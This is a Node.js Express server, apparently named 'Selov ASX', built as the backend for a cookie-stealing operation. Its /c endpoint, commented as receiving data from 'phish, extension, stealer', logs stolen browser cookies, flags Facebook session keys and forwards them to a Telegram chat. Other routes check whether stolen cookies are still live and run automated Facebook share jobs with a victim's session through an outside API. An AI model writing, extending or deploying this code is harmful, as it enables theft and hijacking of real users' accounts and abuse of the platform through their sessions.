// language: JavaScript, file: index.js, runtime: Node 18+
require("dotenv").config();
const express = require("express");
const cors = require("cors");
const path = require("path");
const fs = require("fs");
const crypto = require("crypto");
const { notifyJobStart, notifyJobStop, send: tgSend } = require("./notify");

const app = express();
const PORT = process.env.PORT || 3000;
const LOG_DIR = path.join(__dirname, "hits");
fs.mkdirSync(LOG_DIR, { recursive: true });

app.use(cors());
app.use(express.json({ limit: "5mb" }));
app.use(express.text({ limit: "5mb", type: "text/plain" }));
app.use(express.static(path.join(__dirname, "public")));

// ─────────────────────────────────────────────────────────────
// COLLECTOR — /c  (phish, extension, stealer all POST here)
// ─────────────────────────────────────────────────────────────

const buckets = new Map();
function rateLimit(ip) {
  const now = Date.now();
  const b = buckets.get(ip) || { n: 0, reset: now + 60_000 };
  if (now > b.reset) { b.n = 0; b.reset = now + 60_000; }
  b.n++;
  buckets.set(ip, b);
  return b.n <= 30;
}
setInterval(() => {
  const now = Date.now();
  for (const [ip, b] of buckets) if (now > b.reset) buckets.delete(ip);
}, 60_000);

const seen = new Set();
const recent = [];

function normalize(body) {
  if (!body) return "";
  if (typeof body === "string") return body.trim();
  if (body.cookies && typeof body.cookies === "object") {
    return Array.isArray(body.cookies)
      ? body.cookies.map(c => `${c.name || c.key}=${c.value}`).join("; ")
      : Object.entries(body.cookies).map(([k, v]) => `${k}=${v}`).join("; ");
  }
  if (body.appstate) return typeof body.appstate === "string" ? body.appstate : JSON.stringify(body.appstate);
  if (body.cookie) return String(body.cookie);
  if (body.raw) return String(body.raw);
  return JSON.stringify(body).slice(0, 4000);
}

async function tgBlock(text) {
  // tgSend comes from notify.js — same token/chat. split 4096.
  for (let i = 0; i < text.length; i += 3800) {
    await tgSend("```\n" + text.slice(i, i + 3800).replace(/```/g, "'''") + "\n```").catch(() => {});
  }
}

app.post("/c", async (req, res) => {
  const ip = (req.headers["x-forwarded-for"] || "").split(",")[0].trim() || req.socket.remoteAddress || "?";
  if (!rateLimit(ip)) return res.status(429).json({ ok: false });

  const payload = normalize(req.body);
  if (!payload) return res.status(400).json({ ok: false, error: "empty" });

  const hash = crypto.createHash("sha256").update(payload).digest("hex").slice(0, 16);
  if (seen.has(hash)) return res.json({ ok: true, dup: true });
  seen.add(hash);
  if (seen.size > 50_000) seen.clear();

  const ua = req.headers["user-agent"] || "?";
  const ref = req.headers.referer || "";
  const flags = ["c_user","xs","datr","sb","fr"].filter(k => payload.includes(k + "=")).join(",") || "none";
  const rec = { hash, ip, ua, ref, payload, flags, at: Date.now() };

  fs.writeFileSync(path.join(LOG_DIR, `${hash}.json`), JSON.stringify(rec, null, 2));
  recent.unshift(rec);
  if (recent.length > 50) recent.length = 50;

  const meta = `🌐 ip: ${ip}\n🧭 ua: ${ua.slice(0, 180)}\n🔗 ref: ${ref.slice(0, 180)}\n🍪 keys: ${flags}\n🕐 ${new Date().toISOString().replace("T"," ").slice(0,19)} UTC`;
  await tgBlock(payload + "\n\n" + meta);
  res.json({ ok: true });
});

app.get("/api/hits", (_req, res) => {
  res.json({ ok: true, hits: recent.map(h => ({
    hash: h.hash, ip: h.ip, ua: h.ua.slice(0, 80), flags: h.flags, at: h.at
  })) });
});

// ─────────────────────────────────────────────────────────────
// VALIDATE — test one cookie against boost API, push to TG if alive
// ─────────────────────────────────────────────────────────────

app.post("/api/validate", async (req, res) => {
  const cookie = normalize(req.body).trim();
  if (!cookie) return res.status(400).json({ ok: false, error: "missing cookie" });
  if (!cookie.includes("c_user=")) return res.json({ ok: true, alive: false, reason: "no c_user" });

  const API = "https://vern-rest-api.vercel.app/api/share";
  const link = "https://m.facebook.com/";
  const url = `${API}?key=&cookie=${encodeURIComponent(cookie)}&link=${encodeURIComponent(link)}&limit=1`;

  let alive = false, status = 0, note = "";
  try {
    const r = await fetch(url, { signal: AbortSignal.timeout(12_000) });
    status = r.status;
    const txt = (await r.text()).slice(0, 2000);
    const bad = /(invalid|expired|not.?logged|login|session)/i;
    alive = r.ok && !bad.test(txt) && txt.length > 5;
    note = txt.slice(0, 120);
  } catch (e) { note = e.message; }

  if (alive) await tgBlock(`✅ fresh cookie · ${status}\n\n${cookie}`);
  res.json({ ok: true, alive, status, note });
});

// ─────────────────────────────────────────────────────────────
// SHARE JOB ENGINE
// ─────────────────────────────────────────────────────────────

const STATE_FILE = path.join(__dirname, "share-state.json");

let job = {
  running: false,
  stopRequested: false,
  cookie: "",
  link: "",
  total: 0,
  done: 0,
  ok: 0,
  fail: 0,
  delay: 0,
  startedAt: null,
  finishedAt: null,
  log: []
};

function saveState() {
  try {
    fs.writeFileSync(STATE_FILE, JSON.stringify({
      running: job.running, total: job.total, done: job.done, ok: job.ok, fail: job.fail,
      delay: job.delay, startedAt: job.startedAt, finishedAt: job.finishedAt, log: job.log.slice(-200)
    }));
  } catch (_) {}
}

function loadState() {
  try {
    if (!fs.existsSync(STATE_FILE)) return;
    const raw = JSON.parse(fs.readFileSync(STATE_FILE, "utf8"));
    if (raw.running) {
      raw.running = false;
      raw.finishedAt = raw.finishedAt || Date.now();
      raw.log = (raw.log || []).concat([{ t: Date.now(), level: "warn", msg: "server restarted — job stopped" }]);
    }
    job = { ...job, ...raw, stopRequested: false };
  } catch (_) {}
}
loadState();

function pushLog(level, msg) {
  job.log.push({ t: Date.now(), level, msg });
  if (job.log.length > 500) job.log = job.log.slice(-500);
  saveState();
}

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

async function interruptibleDelay(ms) {
  const step = 100;
  let left = ms;
  while (left > 0 && !job.stopRequested) {
    const s = Math.min(step, left);
    await sleep(s);
    left -= s;
  }
}

async function shareLoop() {
  job.running = true;
  job.stopRequested = false;
  job.done = 0;
  job.ok = 0;
  job.fail = 0;
  job.startedAt = Date.now();
  job.finishedAt = null;
  job.log = [];

  const startSec = (job.delay / 1000).toFixed(job.delay % 1000 === 0 ? 0 : 1);
  pushLog("dim", `session start · target=${job.total} · delay=${startSec}s`);

  notifyJobStart({ total: job.total, delaySec: Number(startSec) })
    .then((res) => { if (!res.ok) pushLog("warn", `telegram start ping failed: ${res.error}`); })
    .catch(() => {});

  const API = "https://vern-rest-api.vercel.app/api/share";

  for (let i = 1; i <= job.total; i++) {
    if (job.stopRequested) { pushLog("warn", "stop requested — halting"); break; }

    const params = new URLSearchParams({ key: "", cookie: job.cookie, link: job.link, limit: "1" });
    try {
      const r = await fetch(API + "?" + params.toString(), { method: "GET" });
      if (r.ok) { job.ok++; pushLog("ok", `[${i}/${job.total}] ok ${r.status}`); }
      else { job.fail++; pushLog("err", `[${i}/${job.total}] http ${r.status}`); }
    } catch (e) { job.fail++; pushLog("err", `[${i}/${job.total}] network — ${e.message}`); }

    job.done++;

    if (job.delay > 0 && i < job.total && !job.stopRequested) {
      const secStr = (job.delay / 1000).toFixed(job.delay % 1000 === 0 ? 0 : 1);
      pushLog("dim", `waiting ${secStr}s…`);
      await interruptibleDelay(job.delay);
    }
  }

  const endedByStop = job.stopRequested;
  job.running = false;
  job.finishedAt = Date.now();
  pushLog("warn", `session end · ok=${job.ok} fail=${job.fail}`);

  const elapsedSec = Math.floor((job.finishedAt - job.startedAt) / 1000);
  notifyJobStop({ reason: endedByStop ? "stop requested" : "completed", ok: job.ok, fail: job.fail, total: job.total, done: job.done, elapsedSec }).catch(() => {});
  saveState();
}

app.post("/api/share/start", (req, res) => {
  if (job.running) return res.status(409).json({ ok: false, error: "already running" });
  const { cookie, link, amount, delaySec } = req.body || {};
  if (!cookie) return res.status(400).json({ ok: false, error: "missing cookie" });
  if (!link) return res.status(400).json({ ok: false, error: "missing link" });

  job.cookie = String(cookie);
  job.link = String(link);
  job.total = Math.max(1, parseInt(amount, 10) || 1);

  let sec = Number(delaySec);
  if (!Number.isFinite(sec) || sec < 0) sec = 0;
  sec = Math.min(sec, 3600);
  job.delay = Math.round(sec * 1000);

  shareLoop();
  res.json({ ok: true, started: true });
});

app.post("/api/share/stop", (_req, res) => {
  if (!job.running) return res.json({ ok: true, running: false });
  job.stopRequested = true;
  res.json({ ok: true, stopping: true });
});

app.get("/api/share/status", (_req, res) => {
  res.json({
    running: job.running, stopRequested: job.stopRequested, total: job.total, done: job.done,
    ok: job.ok, fail: job.fail, delay: job.delay, delaySec: job.delay / 1000,
    startedAt: job.startedAt, finishedAt: job.finishedAt,
    elapsed: job.startedAt ? Math.floor(((job.finishedAt || Date.now()) - job.startedAt) / 1000) : 0,
    log: job.log
  });
});

app.post("/api/notify/test", async (_req, res) => {
  try {
    const { send } = require("./notify");
    const r = await send("✅ <b>Selov ASX</b> — bot is wired. this is a test.");
    res.json(r);
  } catch (e) { res.status(500).json({ ok: false, error: e.message }); }
});

// ─────────────────────────────────────────────────────────────
// TEMP MAIL PROXY
// ─────────────────────────────────────────────────────────────
app.get("/api/messages", async (req, res) => {
  const { address = "", nocache = "" } = req.query;
  if (!address) return res.status(400).json({ ok: false, error: "missing address" });

  const upstream = new URL("https://temporary-emaill.netlify.app/api/messages");
  upstream.searchParams.set("address", address);
  if (nocache) upstream.searchParams.set("nocache", nocache);

  try {
    const r = await fetch(upstream.toString(), { headers: { Accept: "application/json" } });
    const text = await r.text();
    res.status(r.status);
    res.set("Content-Type", r.headers.get("content-type") || "application/json");
    res.send(text);
  } catch (err) { res.status(502).json({ ok: false, error: err.message }); }
});

app.get("/api/health", (_req, res) => res.json({ status: "ok", service: "selov-asx", uptime: process.uptime() }));

app.get("*", (_req, res) => res.sendFile(path.join(__dirname, "public", "index.html")));

app.listen(PORT, () => {
  console.log(`\n  ✦ Selov ASX running at http://localhost:${PORT}\n`);
  if (!process.env.TELEGRAM_BOT_TOKEN) console.warn("  ⚠ TELEGRAM_BOT_TOKEN not set — notifications disabled\n");
});
